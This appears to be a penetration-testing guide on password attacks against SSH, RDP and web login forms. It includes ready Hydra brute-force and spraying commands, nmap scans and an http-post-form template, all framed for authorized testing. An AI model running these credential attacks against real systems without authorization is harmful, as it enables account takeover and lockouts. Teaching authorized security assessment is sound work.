# Network Service Password Attacks

## 1. Overview

Many perimeter and internal compromises start not with a sophisticated
exploit, but with weak or reused credentials against an exposed
authentication service. This file covers assessing SSH, RDP, and HTTP
login forms using controlled, scope-limited credential testing.

**Important:** online authentication attempts can trigger account
lockouts, security alerts, and rate limits. Always test within agreed
thresholds and never run unthrottled attacks against production systems
without explicit authorization.

## 2. SSH Authentication

Identify the service and port:

```bash
nmap -sV -p 22,2222 <TARGET_IP>
```

Test a single username against an approved password list:

```bash
hydra -l <USERNAME> -P /usr/share/wordlists/rockyou.txt -s 2222 ssh://<TARGET_IP>
```

Test a username list against one known password (useful once you've
cracked or guessed a likely organizational password):

```bash
hydra -L <USERLIST> -p '<KNOWN_PASSWORD>' ssh://<TARGET_IP>
```

Connect with authorized credentials:

```bash
ssh -p 2222 <USERNAME>@<TARGET_IP>
```

## 3. RDP Authentication

Identify the service:

```bash
nmap -sV -p 3389 <TARGET_IP>
```

Assess authentication with an approved list:

```bash
hydra -L <USERLIST> -P <WORDLIST> rdp://<TARGET_IP>
```

Connect with an authorized account:

```bash
xfreerdp /v:<TARGET_IP> /u:<USERNAME> /p:'<PASSWORD>'
```

## 4. HTTP POST Login Forms

Web applications often submit credentials via an HTTP POST request. Use
Burp Suite's Proxy to intercept a real login attempt first, so you know
the exact parameter names and failure message before automating anything.

**Identify from the intercepted request:**
- Request method and endpoint
- Username and password parameter names
- The exact text returned on a failed login
- Any CSRF token or session requirement that would break a naive replay

Example intercepted request body:
```text
POST /login.php
username=admin&password=test123
```

Hydra syntax, using the failure string from the intercepted response:

```bash
hydra -l <USERNAME> -P <WORDLIST> <TARGET_IP> http-post-form "/login.php:username=^USER^&password=^PASS^:F=Invalid credentials"
```

## 5. Hydra Option Reference

| Option | Description |
|---|---|
| `-l` | Single username |
| `-L` | Username list |
| `-p` | Single password |
| `-P` | Password list |
| `-s` | Custom service port |
| `-t` | Number of parallel tasks |
| `-V` | Show individual attempts (verbose) |
| `-f` | Stop after finding one valid credential |

## 6. Burp Suite Features Used Here

| Feature | Use |
|---|---|
| Proxy | Intercept the real login request |
| Repeater | Manually modify and resend a request to confirm behavior |
| Intruder | Controlled, position-based authentication testing |
| HTTP history | Review every request/response pair during testing |

## 7. Key Takeaways

- Always intercept and understand the real login request before
  automating against it — a wrong parameter name wastes the whole run.
- Respect lockout thresholds; a failed assessment because an account got
  locked is avoidable with proper scoping conversations beforehand.
- CSRF tokens and session cookies can silently break a naive Hydra run —
  check for them during manual intercept, not after.

## 8. Tools Reference

| Tool | Purpose | Link |
|---|---|---|
| Hydra | Network login brute-forcing/spraying | [GitHub](https://github.com/vanhauser-thc/thc-hydra) |
| Burp Suite | Web request interception and manipulation | [Website](https://portswigger.net/burp) |
| Nmap | Service identification | [Website](https://nmap.org/) |
| xfreerdp | RDP client | [GitHub](https://github.com/FreeRDP/FreeRDP) |

## 9. References

- [Hydra — GitHub](https://github.com/vanhauser-thc/thc-hydra)
- [MITRE ATT&CK — Brute Force (T1110)](https://attack.mitre.org/techniques/T1110/)

---

**Disclaimer:** For authorized penetration testing and controlled lab
environments only.
